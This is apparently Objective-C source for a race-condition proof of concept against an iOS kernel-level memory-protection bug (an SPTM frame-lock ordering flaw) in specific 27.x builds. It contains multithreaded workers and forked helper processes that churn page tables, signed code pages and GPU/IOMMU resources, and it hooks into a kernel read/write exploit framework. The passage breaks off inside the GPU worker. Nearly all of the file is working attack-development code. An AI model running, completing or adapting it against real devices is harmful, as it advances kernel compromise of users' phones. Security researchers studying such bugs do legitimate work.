//
//  sptm_framelock_poc.m
//
//  v20 race/stress PoC for the SPTM per-frame lock acquire-ordering bug live
//  on iOS/iPadOS 27.2-27.3 (SPTM 820.40.24 / 820.60.12) and fixed in 27.4
//  beta (SPTM 820.80.2).
//
//  Confirmed 27.4 fix (t8160, 6 sites):
//    * frame_acquire
//    * iommu_set_page_pinned_state
//    * SPTM_FUNCTIONID_MAP_TABLE (validate_tte)
//    * SPTM_FUNCTIONID_UNMAP_TABLE
//    * SPTM_FUNCTIONID_CONFIGURE_SHAREDREGION
//    * SPTM_FUNCTIONID_SET_SHARED_REGION
//  all change the per-FTE lock acquisition from `cash` (relaxed) to `casah`
//  (acquire). MAP_TABLE additionally reloads frame->type after the lock and
//  feeds the fresh type into the allowed-mapping transition bitmap check.
//
//  v20 targets actual frame retype/acquire paths instead of persistent
//  mprotect loops:
//    1. 32 MiB-aligned leaf page-table twigs: paired threads fault pages in
//       the same empty twig, then replace their pages with PROT_NONE so the
//       leaf table is freed and reallocated every cycle (map_table /
//       unmap_table / page-table retype contention).
//    2. Code-signed __TEXT page RX fault vs writable-private read fault,
//       driven concurrently on the same physical file frame
//       (XNU_USER_EXEC <-> XNU_DEFAULT retype + map_page/unmap_region).
//    3. GPU/IOMMU resource lifecycle churn: create IOSurface + texture, lock
//       and blit, submit without waiting, release while in flight; then
//       immediately fault/unmap a fresh twig page to reclaim freed frames as
//       page tables (iommu_set_page_pinned_state vs retype/free).
//    4. Shared file alias mprotect/mmap/munmap pattern-integrity workers.
//
//  When built inside the Terminus/Astral target (krw.h + darksword.h), v4
//  also adds read-only KRW telemetry: it walks this process's pmap with
//  Terminus's PAPT aperture table, verifies the root/leaf/data path against
//  a marker, and logs leaf page-table physical addresses while twig workers
//  churn them. It never writes page tables or SPTM metadata.
//
//  It is a race/stress oracle, not a reliable exploit. Run after Terminus
//  krw_init() succeeded (or as a standalone root binary on a vulnerable
//  build). Observe console/panic logs and anomaly counts.
//

#ifndef SPTM_FRAMELOCK_KEEP_TERMINUS
#define SPTM_FRAMELOCK_KEEP_TERMINUS 0
#endif
#ifndef SPTM_FRAMELOCK_HAVE_XPF
#define SPTM_FRAMELOCK_HAVE_XPF 1
#endif
#ifndef SPTM_FRAMELOCK_SKIP_PROBES
#define SPTM_FRAMELOCK_SKIP_PROBES 0
#endif

#import "sptm_framelock_poc.h"
#import <Foundation/Foundation.h>
@import IOSurface;
@import Metal;
#include <arpa/inet.h>
#include <compression.h>
#include <crt_externs.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <mach-o/dyld.h>
#include <mach-o/fat.h>
#include <mach/mach.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#ifndef MAP_TPRO
#define MAP_TPRO 0x80000
#endif
#include <sys/sysctl.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#if defined(__has_include)
#  if __has_include("krw.h") && __has_include("krw_private.h")
#    define SPTM_FL_HAVE_TERMINUS 1
#import "krw.h"
#import "krw_private.h"
#  else
#    define SPTM_FL_HAVE_TERMINUS 0
#  endif
#else
#  define SPTM_FL_HAVE_TERMINUS 0
#endif

#if SPTM_FL_HAVE_TERMINUS
extern kern_return_t mach_vm_protect(vm_map_t, mach_vm_address_t,
    mach_vm_size_t, boolean_t, vm_prot_t);
#if SPTM_FRAMELOCK_HAVE_XPF
extern int xpf_start_with_kernel_path(const char *kernelPath,
                                      const char *optSptmPath,
                                      const char *optTxmPath);
extern uint64_t xpf_item_resolve(const char *name);
extern const char *xpf_get_error(void);
extern void xpf_stop(void);
#endif
#endif

static sptm_fl_log_cb gFL_Logger = NULL;
static _Atomic int gFL_Stop = 0;
static _Atomic unsigned long gFL_Anomalies = 0;
static _Atomic unsigned long gFL_Iters[4];

static uint8_t *gPTBase = NULL;
static size_t gPTSpan = 0;
static size_t gPageSize = 0;
static size_t gTwigSpan = 0;
static off_t gFL_SignedFileOff = -1;
static int gFL_SignedFileFd = -1;
static _Atomic uintptr_t gFL_FileRxVa[2];
static _Atomic uintptr_t gFL_FileRwVa[2];
static _Atomic unsigned long gFL_FileGen[2];
static _Atomic int gFL_FileStable[2];
static char gFL_ExePath[PATH_MAX];
static _Atomic int gFL_SignedFileReady = 0;
static id<MTLDevice> gMTLDevice = nil;
static unsigned long gFL_PteChecks = 0;
static unsigned long gFL_PteValid = 0;
static _Atomic int gFL_FileMapErrLogged = 0;
static uint8_t *gFL_GPUArena = NULL;
static _Atomic int gFL_GPUSlotBusy[16];
static _Atomic int gFL_GPUReclaimLock[2];
static _Atomic unsigned long gFL_NoCopyIters = 0;
static _Atomic unsigned long gFL_NoCopyReclaims = 0;
static _Atomic int gFL_NoCopyErrLogged = 0;
static _Atomic unsigned long gFL_ReuseChecks = 0;
static _Atomic unsigned long gFL_ReuseValid = 0;
static _Atomic unsigned long gFL_ReuseL3Hits = 0;
static _Atomic unsigned long gFL_ReuseDataHits = 0;
static _Atomic unsigned long gFL_ReuseMissSlot = 0;
static _Atomic unsigned long gFL_ReuseMissTwig = 0;
static _Atomic unsigned long gFL_ReuseHitLogs = 0;
static _Atomic unsigned long gFL_FileGpuIters = 0;
static _Atomic int gFL_FileGpuErrLogged = 0;
static uint8_t *gFL_DebugMap = NULL;
static uint8_t *gFL_DebugBuf = NULL;
static size_t gFL_DebugSize = 0;
static int gFL_DebugFd = -1;
static char gFL_DebugPath[PATH_MAX];
static _Atomic int gFL_DebugReady = 0;
static _Atomic unsigned long gFL_DebugFaultIters = 0;
static _Atomic unsigned long gFL_DebugPwriteIters = 0;
static _Atomic unsigned long gFL_DebugGpuIters = 0;
static _Atomic int gFL_DebugGpuErrLogged = 0;

struct fl_helper_shared {
    _Atomic int start;
    _Atomic int stop;
    _Atomic int ready;
    long long file_off;
    unsigned long page_size;
    char exe_path[PATH_MAX];
    _Atomic unsigned long iters[4];
};
static struct fl_helper_shared *gFL_HelperShared = NULL;
static pid_t gFL_HelperPids[4] = { -1, -1, -1, -1 };
static int gFL_NHelpers = 0;

static void fl_log(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (gFL_Logger) gFL_Logger(buf);
    else fprintf(stderr, "[sptm-framelock] %s\n", buf);
}

static void fl_sleep_ms(unsigned ms)
{
    usleep(ms * 1000u);
}

static void fl_bump(int worker)
{
    atomic_fetch_add_explicit(&gFL_Iters[worker], 1, memory_order_relaxed);
}

static inline void fl_barrier(void)
{
#if defined(__aarch64__)
    __asm__ volatile("dsb ish" ::: "memory");
#else
    atomic_thread_fence(memory_order_seq_cst);
#endif
}

static inline void fl_cpu_relax(void)
{
#if defined(__aarch64__)
    __asm__ volatile("yield" ::: "memory");
#else
    atomic_thread_fence(memory_order_relaxed);
#endif
}

struct fl_barrier {
    _Atomic unsigned count;
    _Atomic unsigned generation;
    unsigned participants;
};

static void fl_barrier_init(struct fl_barrier *b, unsigned participants)
{
    atomic_store_explicit(&b->count, 0, memory_order_relaxed);
    atomic_store_explicit(&b->generation, 0, memory_order_relaxed);
    b->participants = participants;
}

// Stop-aware sense-reversing barrier. Returns immediately once gFL_Stop is set
// so a shutting-down worker cannot deadlock its partner.
static void fl_barrier_wait(struct fl_barrier *b)
{
    if (!b) return;
    if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) return;
    unsigned gen = atomic_load_explicit(&b->generation, memory_order_acquire);
    unsigned arrived =
        atomic_fetch_add_explicit(&b->count, 1, memory_order_acq_rel) + 1;
    if (arrived == b->participants) {
        atomic_store_explicit(&b->count, 0, memory_order_relaxed);
        atomic_fetch_add_explicit(&b->generation, 1, memory_order_release);
        return;
    }
    while (atomic_load_explicit(&b->generation, memory_order_acquire) == gen) {
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) return;
        fl_cpu_relax();
    }
}

static BOOL fl_version_is_vulnerable(NSString **outBuild)
{
    char build[64] = {0};
    size_t len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) {
        if (outBuild) *outBuild = @"?";
        return NO;
    }
    NSString *b = [NSString stringWithUTF8String:build];
    if (outBuild) *outBuild = b;
    // Fixed in 27.4 beta (24D). Vulnerable across 27.0-27.3.x.
    if ([b hasPrefix:@"24D"]) return NO;
    return [b hasPrefix:@"24A"] || [b hasPrefix:@"24B"] || [b hasPrefix:@"24C"];
}

// ---------------------------------------------------------------------------
// Worker 1: shared file-backed aliases + W^X/map-protect style churn
// ---------------------------------------------------------------------------

struct alias_ctx {
    int fd;
    unsigned bytes;
    unsigned seed;
};

static void *alias_worker(void *arg)
{
    struct alias_ctx *ctx = (struct alias_ctx *)arg;
    if (ctx->fd < 0) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint8_t *a = mmap(NULL, ctx->bytes, PROT_READ | PROT_WRITE,
                          MAP_SHARED, ctx->fd, 0);
        if (a == MAP_FAILED) { fl_sleep_ms(1); continue; }

        uint8_t *b = mmap(NULL, ctx->bytes, PROT_READ | PROT_WRITE,
                          MAP_SHARED, ctx->fd, 0);
        if (b != MAP_FAILED) {
            uint8_t *rb = mmap(NULL, ctx->bytes, PROT_READ, MAP_SHARED,
                               ctx->fd, 0);
            volatile uint8_t *sink = NULL;
            if (rb != MAP_FAILED) sink = (volatile uint8_t *)rb;

            uint8_t pattern = (uint8_t)(0x41u + (i & 0x3Fu));
            size_t off = (i * 37u) % ctx->bytes;
            memset(b, pattern, ctx->bytes);
            fl_barrier();
            uint8_t self = ((volatile uint8_t *)b)[off];
            if (mprotect(a, ctx->bytes, PROT_READ) != 0) { /* ignore */ }
            if (sink && self == pattern) {
                fl_barrier();
                uint8_t got = sink[off];
                if (got != pattern && i > 1) {
                    fl_barrier();
                    uint8_t g2 = sink[off];
                    if (g2 == got && got != pattern) {
                        atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                                  memory_order_relaxed);
                        fl_log("alias pattern mismatch 0x%02x != 0x%02x at iter %lu",
                               got, pattern, i);
                    }
                }
            }

            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_WRITE);
            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_EXEC);
            (void)mprotect(a, ctx->bytes, PROT_NONE);
            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_WRITE);

            if (rb != MAP_FAILED) munmap(rb, ctx->bytes);
            munmap(b, ctx->bytes);
        }

        munmap(a, ctx->bytes);
        fl_bump(0);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 2: paired leaf page-table twig churn
//
// Two threads share one 32 MiB-aligned leaf-table twig and operate on
// different pages inside it. Each cycle faults both pages into the empty
// twig concurrently (racing pmap_expand/sptm_map_table + page-table retype),
// then replaces both mappings with PROT_NONE so the leaf table becomes empty
// and is freed (sptm_unmap_table + PAGE_TABLE -> DEFAULT). The next cycle
// reallocates the twig. MAP_FIXED replacement keeps the reserved VA range
// populated at all times, so no other mmap(NULL) can land inside it.
// ---------------------------------------------------------------------------

struct twig_ctx {
    size_t offset;
    unsigned seed;
    struct fl_barrier *barrier;
};

static void *twig_worker(void *arg)
{
    struct twig_ctx *ctx = (struct twig_ctx *)arg;
    const size_t pg = gPageSize;
    uint8_t *slot = gPTBase + ctx->offset;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        fl_barrier_wait(ctx->barrier);

        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        uint8_t *p = mmap(slot, pg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            p[0] = (uint8_t)(i + ctx->seed);
            p[pg - 1] = (uint8_t)(i ^ ctx->seed);
            (void)mprotect(p, pg, PROT_READ);
        }

        fl_barrier_wait(ctx->barrier);

        // Replace with a PROT_NONE VMA. This drops the mapping/PTE without
        // leaving a hole in the reserved arena. When both pages in the twig
        // are gone the leaf page table is freed/retyped.
        (void)mmap(slot, pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);

        fl_bump(1);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 3: code-signed file page RX <-> writable-private retype
// ---------------------------------------------------------------------------

static off_t fl_find_signed_page_offset(const char *path)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;

    const off_t pg = (off_t)getpagesize();
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size < pg) {
        close(fd);
        return -1;
    }

    off_t slice_off = 0;
    uint32_t magic = 0;
    if (pread(fd, &magic, sizeof(magic), 0) != (ssize_t)sizeof(magic)) {
        close(fd);
        return -1;
    }
    if (magic == FAT_MAGIC || magic == FAT_CIGAM) {
        struct fat_header fh;
        if (pread(fd, &fh, sizeof(fh), 0) != (ssize_t)sizeof(fh)) {
            close(fd);
            return -1;
        }
        uint32_t n = ntohl(fh.nfat_arch);
        if (n > 64) n = 64;
        for (uint32_t i = 0; i < n; i++) {
            struct fat_arch fa;
            off_t pos = (off_t)sizeof(fh) + (off_t)i * (off_t)sizeof(fa);
            if (pread(fd, &fa, sizeof(fa), pos) != (ssize_t)sizeof(fa))
                break;
            int32_t cpu = (int32_t)ntohl((uint32_t)fa.cputype);
            if (cpu == CPU_TYPE_ARM64) {
                slice_off = (off_t)ntohl((uint32_t)fa.offset);
                break;
            }
        }
        if (slice_off <= 0) {
            close(fd);
            return -1;
        }
    }

    struct mach_header_64 mh;
    if (pread(fd, &mh, sizeof(mh), slice_off) != (ssize_t)sizeof(mh) ||
        mh.magic != MH_MAGIC_64) {
        close(fd);
        return -1;
    }

    uint32_t lc_size = mh.sizeofcmds;
    if (lc_size == 0 || lc_size > (4u * 1024u * 1024u)) {
        close(fd);
        return -1;
    }
    uint8_t *lc_buf = (uint8_t *)malloc(lc_size);
    if (!lc_buf) {
        close(fd);
        return -1;
    }
    if (pread(fd, lc_buf, lc_size,
              slice_off + (off_t)sizeof(mh)) != (ssize_t)lc_size) {
        free(lc_buf);
        close(fd);
        return -1;
    }

    uint64_t text_fileoff = 0, text_filesize = 0;
    BOOL have_text = NO;
    BOOL have_cstring = NO;
    off_t cstring_off = -1;

    uint32_t cursor = 0;
    while (cursor + sizeof(struct load_command) <= lc_size) {
        struct load_command *lc =
            (struct load_command *)(lc_buf + cursor);
        if (lc->cmdsize < sizeof(struct load_command) ||
            cursor + lc->cmdsize > lc_size) break;
        if (lc->cmd == LC_SEGMENT_64 &&
            lc->cmdsize >= sizeof(struct segment_command_64)) {
            struct segment_command_64 *seg =
                (struct segment_command_64 *)lc;
            if (strncmp(seg->segname, "__TEXT", 16) == 0) {
                text_fileoff = seg->fileoff;
                text_filesize = seg->filesize;
                have_text = YES;
            }
            uint32_t sect_count = seg->nsects;
            uint32_t need = (uint32_t)sizeof(struct segment_command_64);
            if (sect_count <= (lc->cmdsize - need) /
                                  sizeof(struct section_64)) {
                struct section_64 *sects =
                    (struct section_64 *)((uint8_t *)seg + need);
                for (uint32_t j = 0; j < sect_count; j++) {
                    if (strncmp(sects[j].segname, "__TEXT", 16) == 0 &&
                        strncmp(sects[j].sectname, "__cstring", 16) == 0) {
                        cstring_off = (off_t)sects[j].offset;
                        have_cstring = YES;
                    }
                }
            }
        }
        cursor += lc->cmdsize;
    }
    free(lc_buf);

    if (!have_text || text_filesize < (uint64_t)pg) {
        close(fd);
        return -1;
    }

    off_t chosen = -1;
    if (have_cstring && cstring_off > 0) {
        off_t aligned = (cstring_off / pg) * pg;
        // Do not use file page 0 (Mach-O header) if another page exists.
        if (aligned >= (off_t)text_fileoff &&
            aligned + pg <= (off_t)st.st_size &&
            (uint64_t)aligned + (uint64_t)pg <=
                text_fileoff + text_filesize &&
            text_filesize >= (uint64_t)(2 * pg)) {
            chosen = aligned;
        }
    }
    if (chosen < 0 && text_filesize >= (uint64_t)(2 * pg)) {
        // Fallback: last page of __TEXT, away from the entry/header pages.
        uint64_t last = text_fileoff + text_filesize - (uint64_t)pg;
        uint64_t aligned = last & ~((uint64_t)pg - 1);
        if (aligned + (uint64_t)pg <= (uint64_t)st.st_size)
            chosen = (off_t)aligned;
    }
    close(fd);
    return chosen;
}

// ---------------------------------------------------------------------------
// Cross-pmap helper processes (forked before Terminus init)
//
// Forking before krw_init avoids inheriting the active Terminus socket
// carrier descriptors. Each child uses only raw syscalls (no ObjC/ARC) and
// runs in its own pmap, so file-page frame retypes and leaf-table alloc/free
// occur concurrently with the parent on the same physical frames without
// sharing the parent's pmap lock.
// ---------------------------------------------------------------------------

static void __attribute__((noreturn)) fl_helper_child_main(int child_index)
{
    struct fl_helper_shared *sh = gFL_HelperShared;
    const size_t pg = (size_t)sh->page_size;
    const off_t off = (off_t)sh->file_off;
    int fd = open(sh->exe_path, O_RDONLY);

    uint8_t *twigArena = NULL;
    size_t twig = 2048u * pg;
    if ((child_index & 1) != 0 && twig > 0) {
        void *raw = mmap(NULL, twig * 2u, PROT_NONE,
                         MAP_PRIVATE | MAP_ANON, -1, 0);
        if (raw != MAP_FAILED) {
            uintptr_t aligned = ((uintptr_t)raw + twig - 1u) &
                                ~(uintptr_t)(twig - 1u);
            twigArena = (uint8_t *)aligned;
        }
    }

    while (!atomic_load_explicit(&sh->start, memory_order_acquire)) {
        if (atomic_load_explicit(&sh->stop, memory_order_relaxed)) _exit(0);
        usleep(200);
    }

    unsigned long i = 0;
    while (!atomic_load_explicit(&sh->stop, memory_order_relaxed)) {
        if ((child_index & 1) == 0) {
            // Cross-pmap signed __TEXT frame retype hammer.
            if (fd >= 0) {
                uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                   MAP_PRIVATE, fd, off);
                uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE, fd, off);
                if (rx != MAP_FAILED) {
                    volatile uint8_t v = rx[0];
                    (void)v;
                }
                if (rw != MAP_FAILED) {
                    volatile uint8_t v = rw[pg / 2u];
                    (void)v;
                }
                if (rw != MAP_FAILED) munmap(rw, pg);
                if (rx != MAP_FAILED) munmap(rx, pg);
            } else {
                usleep(1000);
            }
        } else if (twigArena) {
            // Cross-pmap leaf page-table twig allocate/free churn.
            uint8_t *p = mmap(twigArena, pg, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p != MAP_FAILED) {
                p[0] = (uint8_t)i;
                p[pg - 1u] = (uint8_t)(i >> 8);
            }
            (void)mmap(twigArena, pg, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        } else {
            usleep(1000);
        }
        i++;
        atomic_fetch_add_explicit(&sh->iters[child_index], 1,
                                  memory_order_relaxed);
    }

    if (fd >= 0) close(fd);
    _exit(0);
}

int sptm_framelock_poc_prepare_helpers(void)
{
    if (gFL_NHelpers > 0) return 0;
    gPageSize = (size_t)getpagesize();
    if (gPageSize == 0) gPageSize = 0x4000;

    NSString *exe = [NSBundle mainBundle].executablePath;
    if (!exe.length) {
        char pathBuf[PATH_MAX] = {0};
        uint32_t size = (uint32_t)sizeof(pathBuf);
        if (_NSGetExecutablePath(pathBuf, &size) == 0)
            exe = [NSString stringWithUTF8String:pathBuf];
    }
    if (!exe.length) { errno = ENOENT; return -1; }
    off_t off = fl_find_signed_page_offset(exe.fileSystemRepresentation);
    if (off < 0) { errno = ENOENT; return -1; }

    NSString *tmpPath = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-helper-XXXXXX"];
    char *tmpl = strdup(tmpPath.fileSystemRepresentation);
    int shmfd = tmpl ? mkstemp(tmpl) : -1;
    if (tmpl) unlink(tmpl);
    free(tmpl);
    if (shmfd < 0) { int e = errno; errno = e; return -1; }
    if (ftruncate(shmfd, (off_t)sizeof(struct fl_helper_shared)) != 0) {
        int e = errno;
        close(shmfd);
        errno = e;
        return -1;
    }
    void *mem = mmap(NULL, sizeof(struct fl_helper_shared),
                     PROT_READ | PROT_WRITE, MAP_SHARED, shmfd, 0);
    close(shmfd);
    if (mem == MAP_FAILED) { int e = errno; errno = e; return -1; }
    struct fl_helper_shared *sh = (struct fl_helper_shared *)mem;
    memset(sh, 0, sizeof(*sh));
    sh->file_off = (long long)off;
    sh->page_size = (unsigned long)gPageSize;
    strlcpy(sh->exe_path, exe.fileSystemRepresentation, sizeof(sh->exe_path));
    gFL_HelperShared = sh;

    for (int idx = 0; idx < 4; idx++) {
        pid_t pid = fork();
        if (pid == 0) {
            fl_helper_child_main(idx);
        } else if (pid > 0) {
            gFL_HelperPids[idx] = pid;
            gFL_NHelpers++;
        } else {
            int e = errno;
            errno = e;
            break;
        }
    }
    if (gFL_NHelpers == 0) {
        int e = errno;
        munmap(sh, sizeof(*sh));
        gFL_HelperShared = NULL;
        errno = e;
        return -1;
    }
    return 0;
}

void sptm_framelock_poc_cleanup_helpers(void)
{
    if (gFL_HelperShared) {
        atomic_store_explicit(&gFL_HelperShared->stop, 1, memory_order_release);
    }
    for (int i = 0; i < gFL_NHelpers; i++) {
        if (gFL_HelperPids[i] > 0) {
            int st = 0;
            while (waitpid(gFL_HelperPids[i], &st, 0) < 0 && errno == EINTR) {}
            gFL_HelperPids[i] = -1;
        }
    }
    if (gFL_HelperShared) {
        munmap(gFL_HelperShared, sizeof(*gFL_HelperShared));
        gFL_HelperShared = NULL;
    }
    gFL_NHelpers = 0;
}

struct file_ctx {
    unsigned seed;
    int index;
    int fd;
    struct fl_barrier *barrier;
};

static void *file_retype_worker(void *arg)
{
    struct file_ctx *ctx = (struct file_ctx *)arg;
    if (!atomic_load_explicit(&gFL_SignedFileReady, memory_order_acquire) ||
        ctx->fd < 0) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }
    const size_t pg = gPageSize;
    const off_t off = gFL_SignedFileOff;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        // Both file workers start together and race the same physical signed
        // __TEXT page (same file offset/frame) through RX and writable-private
        // faults, then tear down together. Current VAs are published while the
        // mappings are held stable so the main thread can sample their PTEs.
        fl_barrier_wait(ctx->barrier);
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        // Executable mapping of a signed __TEXT page: faulting it enters the
        // frame as XNU_USER_EXEC.
        uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                           MAP_PRIVATE, ctx->fd, off);
        int rxErr = (rx == MAP_FAILED) ? errno : 0;
        // Writable private mapping of the same file page. A read fault keeps
        // the same physical vnode page (no COW) while asking pmap for a
        // writable mapping, which can retype the frame to XNU_DEFAULT.
        uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE, ctx->fd, off);
        int rwErr = (rw == MAP_FAILED) ? errno : 0;
        if ((rx == MAP_FAILED || rw == MAP_FAILED) &&
            atomic_exchange_explicit(&gFL_FileMapErrLogged, 1,
                                     memory_order_relaxed) == 0) {
            fl_log("file worker mmap failed idx=%d rx=%p(errno=%d) "
                   "rw=%p(errno=%d) fd=%d off=0x%llx",
                   ctx->index, rx, rxErr, rw, rwErr,
                   ctx->fd, (unsigned long long)off);
        }

        if (rx != MAP_FAILED) {
            volatile uint8_t v = rx[0];
            (void)v;
        }
        if (rw != MAP_FAILED) {
            volatile uint8_t v = rw[pg / 2];
            (void)v;
        }

        // Consistency oracle on the retyped signed frame: RX and RW private
        // mappings of an unmodified file page must read identical contents.
        if (rx != MAP_FAILED && rw != MAP_FAILED) {
            fl_barrier();
            uint64_t a = *(volatile uint64_t *)(rx + 0x100);
            uint64_t b = *(volatile uint64_t *)(rw + 0x100);
            if (a != b) {
                fl_barrier();
                uint64_t a2 = *(volatile uint64_t *)(rx + 0x100);
                uint64_t b2 = *(volatile uint64_t *)(rw + 0x100);
                if (a2 == a && b2 == b && a != b && i > 1) {
                    atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                              memory_order_relaxed);
                    fl_log("signed frame mismatch rx=0x%llx rw=0x%llx iter=%lu",
                           (unsigned long long)a, (unsigned long long)b, i);
                }
            }
        }

        if (rx != MAP_FAILED && rw != MAP_FAILED) {
            atomic_fetch_add_explicit(&gFL_FileGen[ctx->index], 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_FileRxVa[ctx->index],
                                  (uintptr_t)rx, memory_order_relaxed);
            atomic_store_explicit(&gFL_FileRwVa[ctx->index],
                                  (uintptr_t)rw, memory_order_relaxed);
            atomic_store_explicit(&gFL_FileStable[ctx->index], 1,
                                  memory_order_release);
            // Hold both maps stable briefly so the 100 ms KRW PTE sampler
            // reliably observes the RX/RW mappings while they are live.
            usleep(1000);
        }

        fl_barrier_wait(ctx->barrier);
        atomic_store_explicit(&gFL_FileStable[ctx->index], 0,
                              memory_order_release);
        atomic_store_explicit(&gFL_FileRxVa[ctx->index], 0,
                              memory_order_relaxed);
        atomic_store_explicit(&gFL_FileRwVa[ctx->index], 0,
                              memory_order_relaxed);
        if (rw != MAP_FAILED) munmap(rw, pg);
        if (rx != MAP_FAILED) munmap(rx, pg);
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;
        fl_bump(2);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 4: GPU/IOMMU resource lifecycle churn + immediate twig reclaim
// ---------------------------------------------------------------------------

struct gpu_ctx {
    int index;
    size_t reclaimOffset;
};

static void *gpu_churn_worker(void *arg)
{
    struct gpu_ctx *ctx = (struct gpu_ctx *)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *dstDesc =
        [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                           width:256
                                                          height:256
                                                       mipmapped:NO];
    dstDesc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    dstDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> dst = [device newTextureWithDescriptor:dstDesc];

    NSArray<NSNumber *> *widths = @[ @64, @128, @192, @256 ];
    NSMutableArray<NSDictionary *> *propDicts =
        [NSMutableArray arrayWithCapacity:widths.count];
    for (NSNumber *wn in widths) {
        unsigned w = wn.unsignedIntValue;
        [propDicts addObject:@{
            (NSString *)kIOSurfaceWidth: @(w),
            (NSString *)kIOSurfaceHeight: @(w),
            (NSString *)kIOSurfaceBytesPerRow: @(w * 4u),
            (NSString *)kIOSurfaceBytesPerElement: @4,
            (NSString *)kIOSurfacePixelFormat: @0x42475241,
            (NSString *)kIOSurfaceAllocSize: @(w * w * 4u),
        }];
    }

    NSMutableArray<id<MTLCommandBuffer>> *inFlight =
        [NSMutableArray arrayWithCapacity:16];

    unsigned long i = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            NSUInteger vi = (NSUInteger)(i & 3u);
            unsigned w = widths[vi].unsignedIntValue;
            NSDictionary *props = propDicts[vi];

            IOSurfaceRef surf =
                IOSurfaceCreate((__bridge CFDictionaryRef)props);
            if (surf) {
                IOSurfaceLock(surf, 0, NULL);
                void *base = IOSurfaceGetBaseAddress(surf);
                if (base) {
                    size_t surfaceBytes = (size_t)w * (size_t)w * 4u;
                    volatile uint8_t *vp = (volatile uint8_t *)base;
                    for (size_t off = 0; off < surfaceBytes; off += gPageSize)
                        vp[off] = (uint8_t)((i + (unsigned long)ctx->index) & 0xFF);
                    if (surfaceBytes > 0)
                        vp[surfaceBytes - 1] = (uint8_t)(i ^ 0x5A);
                }
                IOSurfaceUnlock(surf, 0, NULL);

                MTLTextureDescriptor *srcDesc =
                    [MTLTextureDescriptor
                        texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                     width:w
                                                    height:w
                                                 mipmapped:NO];
                srcDesc.usage = MTLTextureUsageShaderRead;
                srcDesc.storageMode = MTLStorageModeShared;
                id<MTLTexture> src =
                    [device newTextureWithDescriptor:srcDesc
                                           iosurface:surf
                                               plane:0];
                CFRelease(surf);

                if (src) {
                    id<MTLCommandBuffer> cb = [queue commandBuffer];
                    id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
                    if (blit) {
                        [blit copyFromTexture:src
                                 sourceSlice:0
                                 sourceLevel:0
                                sourceOrigin:MTLOriginMake(0, 0, 0)
                                  sourceSize:MTLSizeMake(w, w, 1)
                                   toTexture:dst
                            destinationSlice:0
                            destinationLevel:0
                          destinationOrigin:MTLOriginMake(0, 0, 0)];
                        [blit endEncoding];
                    }
                    [cb commit];

                    // Keep up to 16 command buffers in flight. src/surface
                    // locals die when this autorelease pool drains, while the
                    // command buffer may still be running on the GPU.
                    if (inFlight.count >= 16) {
                        id<MTLCommandBuffer> old = inFlight.firstObject;
                        if (old.status != MTLCommandBufferStatusCompleted)
                            [old waitUntilCompleted];
                        [inFlight removeObjectAtIndex:0];
                    }
                    [inFlight addObject:cb];
                }
            }
        }

        // Immediately churn this worker's dedicated twig right after the GPU
        // resources were released: allocate a fresh leaf table and data page,
        // then free them, so recently unpinned IOSurface frames can be reused
